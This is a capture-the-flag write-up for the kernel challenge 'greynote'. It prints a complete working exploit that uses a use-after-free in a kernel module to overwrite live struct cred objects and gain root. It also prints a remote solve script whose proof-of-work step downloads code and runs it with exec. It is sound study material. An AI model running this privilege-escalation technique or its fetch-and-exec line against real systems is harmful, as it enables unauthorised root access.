# greynote — Pwn (964 pts)

**Flag:** `grey{i sure hope you didn't cheese that challenge somehow U_U}`

## Challenge

> Just a really normal pwn challenge, nothing special... Right?

**Remote:** `nc challs.nusgreyhats.org 31367`

Handout: `dist-greynote.zip` — a QEMU boot image (`bzImage` + `rootfs.cpio.gz`) and a `run.sh`.

## Recon

**Kernel / boot environment**

```
qemu-system-x86_64 -m 512M -nographic -no-reboot \
  -cpu qemu64,+smep,+smap -smp cores=2 \
  -kernel bzImage -initrd rootfs.cpio.gz \
  -append "console=ttyS0 oops=panic quiet loglevel=0 panic=-1 kaslr"
```

- Linux 7.0.10; KASLR on; SMEP + SMAP enforced; `kptr_restrict=1`; `dmesg_restrict=1`; `printk=0`.
- `/init` loads `greynote.ko`, creates `/flag` (root:root, 0400), then drops to user `user` (uid 1000).

**Module surface — `greynote.ko`**

The module registers a misc device `/dev/greynote` and creates a dedicated `kmem_cache` named `"greynote"` with object size `0x400`. A global `notes[4096]` array holds the allocated pointers.

Four ioctls are exported via `gn_ioctl`:

| Ioctl | Code | Semantics |
|---|---|---|
| `GN_ALLOC` | `0x40086710` | `kmem_cache_alloc(note_cache, GFP_KERNEL)` → `notes[idx]`; requires `idx ≤ 0xfff` and slot empty |
| `GN_FREE` | `0x40086711` | `kmem_cache_free(note_cache, notes[idx])`; **does NOT clear `notes[idx]`** |
| `GN_WRITE` | `0xc0186712` | `copy_from_user(notes[idx], buf, size)` with `size ≤ 0x400` |
| `GN_READ` | `0xc0186713` | `copy_to_user(buf, notes[idx], size)` with `size ≤ 0x400` |

**Slab facts (from `/sys/kernel/slab/greynote`)**

- `object_size=1024`, `objs_per_slab=16`, `order=2`, `aliases=0`, `sheaf_capacity=12`
- No redzone, no poison, no sanity, no store_user — freed object bytes are **not** zeroed or tagged.

## Vulnerability / key insight

**Bug class: UAF via missing pointer clear after slab free**

`GN_FREE` calls `kmem_cache_free` but leaves `notes[idx]` pointing at the freed object. Any subsequent `GN_READ` or `GN_WRITE` through that index reads from / writes to freed kernel memory — a classic use-after-free on a dedicated slab cache.

**Consequences:**
1. **UAF read** — scan freed slab memory for recognisable kernel objects.
2. **UAF write** — overwrite the in-kernel representation of those objects.
3. **Repeat-free / aliasing** — free the same pointer twice; allocate a new index, both it and the stale index share the same slab slot.

**General technique: cross-cache credential hijacking without KASLR**

Because the greynote cache is dedicated (`aliases=0`) and isolated from `kmalloc-1024`, the usual path (heap spray → `kmalloc` overlap → KASLR leak → RIP control) doesn't apply directly. A cleaner route exists when the *only* goal is privilege escalation and no KASLR leak is needed:

> Drain the target cache entirely so its pages are returned to the buddy allocator. Then force allocations of a different, smaller cache (`cred_jar`, which holds `struct cred`) in high volume. The page reclaimer may hand those pages back to the greynote cache region. Stale greynote pointers then alias live `struct cred` objects; a direct in-place patch to zero the UID/GID fields and inflate the capabilities word grants root without any kernel text pointer.

This sidesteps KASLR entirely: we never need a kernel base address because we are patching data objects whose layout we control, not hijacking control flow.

**Why `struct cred` is easy to identify**

A freshly allocated `struct cred` for uid=1000 has a predictable shape:

- `usage` (offset `+0x00`, 8 bytes): small nonzero refcount (usually 1–4).
- Eight consecutive `uint32_t` UID/GID fields at offsets `+0x08` through `+0x27` (real uid, effective uid, saved uid, fs uid × 2 + gid equivalents): all `1000`.
- Capability words at `+0x38/+0x40/+0x48`: bounding/inheritable/permitted/effective sets.

Scanning freed note slots for eight consecutive `1000` words is a reliable fingerprint.

## Exploitation

### Step 1 — Drain the greynote cache

Allocate all 4096 note slots (`GN_ALLOC` for index 0–4095), then free all 4096 (`GN_FREE` for index 0–4095). This exhausts the dedicated kmem cache and forces its pages to be returned to the buddy allocator, making them eligible for reuse by other caches.

```c
for (int i = 0; i < NOTES; i++) { A(i); W(i, buf, sizeof(buf)); }
for (int i = 0; i < NOTES; i++) F(i);
```

### Step 2 — Mass-allocate `struct cred` from `cred_jar`

Fork 320 child processes. Each child calls `setresgid(1000,1000,1000)`, `setresuid(1000,1000,1000)`, `setfsuid(1000)` in a tight loop — 200 iterations each — forcing the kernel to allocate hundreds of fresh `struct cred` objects. `struct cred` lives in `cred_jar`, which under pressure will receive pages reclaimed from the now-empty greynote region.

Children then signal readiness and wait for the parent to trigger their `/flag` read.

### Step 3 — Scan stale notes for credential fingerprint

The parent iterates all 4096 stale note pointers. For each, it issues `GN_READ` to read 0x400 bytes of the (potentially reclaimed) memory. It applies `looks_like_cred()`:

```c
static int looks_like_cred(const uint8_t *b) {
    const uint32_t *u = (const uint32_t *)(b + 8);
    int n = 0;
    for (int i = 0; i < 8; i++) n += (u[i] == 1000);
    uint64_t usage = *(const uint64_t *)b;
    return n >= 6 && usage > 0 && usage < 0x100000;
}
```

At least 6 of the 8 UID/GID words must equal `1000`, and the usage refcount must be small and nonzero.

### Step 4 — Patch the cred in place

For each matching slot, overwrite the first `0x80` bytes via `GN_WRITE`:

```c
static void patch_cred(uint8_t *b) {
    memset(b + 8, 0, 8 * 4);                            // zero uid/gid words → root
    *(uint64_t *)(b + 0x38) = 0x000001ffffffffffULL;    // permitted caps → all
    *(uint64_t *)(b + 0x40) = 0x000001ffffffffffULL;    // effective caps → all
    *(uint64_t *)(b + 0x48) = 0x000001ffffffffffULL;    // bounding caps → all
}
```

This modifies the live `struct cred` of the child process in the kernel, granting root.

### Step 5 — Signal children to read `/flag`

The parent writes one byte to each child's `go` pipe. Children attempt `open("/flag", O_RDONLY)` and print the contents with the `FLAG:` prefix.

Local QEMU check: `patched=14`, multiple `FLAG:grey{fake_flag_for_testing}`, `ok=11`.

### Step 6 — Remote transport (`solve.py`)

The service runs behind a kCTF proof-of-work gating. `solve.py`:
1. Connects to `nc challs.nusgreyhats.org 31367`.
2. Receives the PoW challenge token (`s.<base64>`), solves it via the `kctf-pow` helper, sends the solution.
3. Waits for a shell prompt (`$ `).
4. Disables echo (`stty -echo`).
5. Uploads the statically-compiled `exploit` binary as gzip+base64 heredoc chunks, decodes and makes it executable at `/tmp/gn`.
6. Runs `/tmp/gn` and watches stdout for `grey{...}` within 90 seconds.

### Final solve script

The complete remote exploit (`solve/attempt-codex-02/solve.py` + `exploit.c`):

**`exploit.c`** (compile statically: `musl-gcc -static -O2 -o exploit exploit.c`)

```c
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sched.h>
#include <sys/fsuid.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#define GN_ALLOC 0x40086710UL
#define GN_FREE  0x40086711UL
#define GN_WRITE 0xc0186712UL
#define GN_READ  0xc0186713UL
#define NOTES 4096
#define KIDS 320

struct req { uint64_t idx, size; void *buf; };

static int fd;
static long A(uint64_t i){ return ioctl(fd, GN_ALLOC, i); }
static long F(uint64_t i){ return ioctl(fd, GN_FREE, i); }
static long W(uint64_t i, void *b, uint64_t n){ struct req r={i,n,b}; return ioctl(fd, GN_WRITE, &r); }
static long R(uint64_t i, void *b, uint64_t n){ struct req r={i,n,b}; return ioctl(fd, GN_READ, &r); }

static int looks_like_cred(const uint8_t *b) {
    const uint32_t *u = (const uint32_t *)(b + 8);
    int n = 0;
    for (int i = 0; i < 8; i++) n += (u[i] == 1000);
    uint64_t usage = *(const uint64_t *)b;
    return n >= 6 && usage > 0 && usage < 0x100000;
}

static void patch_cred(uint8_t *b) {
    memset(b + 8, 0, 8 * 4);
    *(uint64_t *)(b + 0x38) = 0x000001ffffffffffULL;
    *(uint64_t *)(b + 0x40) = 0x000001ffffffffffULL;
    *(uint64_t *)(b + 0x48) = 0x000001ffffffffffULL;
}

static void child(int rfd, int wfd) {
    char c;
    prctl(PR_SET_NAME, "gn-x", 0, 0, 0);
    for (int i = 0; i < 200; i++) {
        (void)setresgid(1000, 1000, 1000);
        (void)setresuid(1000, 1000, 1000);
        (void)setfsuid(1000);
    }
    if (write(wfd, "r", 1) != 1) _exit(2);
    if (read(rfd, &c, 1) != 1) _exit(3);
    int f = open("/flag", O_RDONLY);
    if (f >= 0) {
        char flag[256] = {0};
        ssize_t n = read(f, flag, sizeof(flag) - 1);
        if (n > 0) { flag[n] = 0; printf("FLAG:%s\n", flag); fflush(stdout); _exit(0); }
    }
    _exit(1);
}

int main(void) {
    uint8_t buf[0x400];
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(0, &set);
    sched_setaffinity(0, sizeof(set), &set);
    fd = open("/dev/greynote", O_RDWR);
    if (fd < 0) return 1;
    for (int i = 0; i < NOTES; i++) { memset(buf, 0x41+(i&15), sizeof(buf)); A(i); W(i, buf, sizeof(buf)); }
    for (int i = 0; i < NOTES; i++) F(i);
    int go[KIDS][2], ready[KIDS][2];
    pid_t kids[KIDS];
    int nk = 0;
    for (; nk < KIDS; nk++) {
        if (pipe(go[nk]) || pipe(ready[nk])) break;
        pid_t p = fork();
        if (p < 0) break;
        if (p == 0) { close(go[nk][1]); close(ready[nk][0]); child(go[nk][0], ready[nk][1]); }
        kids[nk] = p; close(go[nk][0]); close(ready[nk][1]);
    }
    for (int i = 0; i < nk; i++) { char c; (void)read(ready[i][0], &c, 1); }
    int hits = 0;
    for (int i = 0; i < NOTES; i++) {
        memset(buf, 0, sizeof(buf));
        if (R(i, buf, sizeof(buf)) < 0) continue;
        if (!looks_like_cred(buf)) continue;
        patch_cred(buf);
        if (W(i, buf, 0x80) == 0) hits++;
    }
    printf("patched=%d\n", hits); fflush(stdout);
    for (int i = 0; i < nk; i++) (void)write(go[i][1], "x", 1);
    int ok = 0;
    for (int i = 0; i < nk; i++) { int st=0; waitpid(kids[i],&st,0); if(WIFEXITED(st)&&WEXITSTATUS(st)==0) ok++; }
    printf("ok=%d\n", ok);
    return ok ? 0 : 4;
}
```

**`solve.py`** (remote transport + PoW)

```python
#!/usr/bin/env python3
from pwn import *
import base64, gzip, pathlib, re, subprocess, sys, time

HOST = "challs.nusgreyhats.org"
PORT = 31367
HERE = pathlib.Path(__file__).resolve().parent
BIN  = HERE / "exploit"
POW_RE = re.compile(rb"solve (s\.[A-Za-z0-9+/=._-]+)")

def wait_shell(io):
    data = io.recvuntil(b"Solution? ", timeout=20)
    m = POW_RE.search(data)
    if m:
        chal = m.group(1).decode()
        sol = subprocess.check_output(
            [sys.executable, "-c",
             "import urllib.request,sys; exec(urllib.request.urlopen('https://goo.gle/kctf-pow').read())",
             "solve", chal], timeout=80).strip()
        io.sendline(sol)
    data += io.recvuntil(b"$ ", timeout=45)
    return data

def upload(io, blob):
    packed = base64.b64encode(gzip.compress(blob, compresslevel=9)).decode()
    io.sendline(b"cat >/tmp/gn.b64 <<'EOF'")
    for i in range(0, len(packed), 768):
        io.sendline(packed[i:i+768].encode())
    io.sendline(b"EOF")
    io.sendline(b"base64 -d /tmp/gn.b64 >/tmp/gn.gz")
    io.sendline(b"gzip -d /tmp/gn.gz")
    io.sendline(b"chmod +x /tmp/gn")

def main():
    blob = BIN.read_bytes()
    context.log_level = "info"
    io = remote(HOST, PORT)
    wait_shell(io)
    io.sendline(b"stty -echo")
    io.recvuntil(b"$ ", timeout=5)
    upload(io, blob)
    io.recvuntil(b"$ ", timeout=10)
    io.sendline(b"/tmp/gn")
    out = b""; end = time.time() + 90; m = None
    while time.time() < end:
        chunk = io.recv(timeout=2)
        if chunk:
            out += chunk
            m = re.search(rb"grey\{[^}\r\n]*\}", out)
            if m: break
        elif b"ok=0" in out: break
    io.close()
    if not m: raise SystemExit(1)
    print(m.group(0).decode())

if __name__ == "__main__":
    main()
```

## Flag + lesson

`grey{i sure hope you didn't cheese that challenge somehow U_U}`

**Why it worked:** The greynote module's `GN_FREE` ioctl forgot to clear `notes[idx]`, creating persistent UAF pointers into a dedicated slab cache. By fully draining the cache and then mass-allocating `struct cred` objects (via repeated `setresuid/setresgid` calls from child processes), we forced the kernel's buddy allocator to hand pages that once belonged to the greynote cache to `cred_jar`. The stale pointers now aliased live credential objects; scanning for the well-known `uid=1000` pattern identified them, and a direct in-place write zeroed the UIDs and inflated capabilities to root — no KASLR bypass, no RIP control, no kernel text pointer needed.

**Reusable lesson:** When a kernel module exposes a dedicated slab cache with UAF primitives, *cross-cache credential hijacking* is often the simplest path to root. Drain the dedicated cache, force heavy `struct cred` allocation in children, scan stale pointers for the UID fingerprint, patch in place. The technique works even under full KASLR + SMEP + SMAP because it operates on data objects, not code pointers.
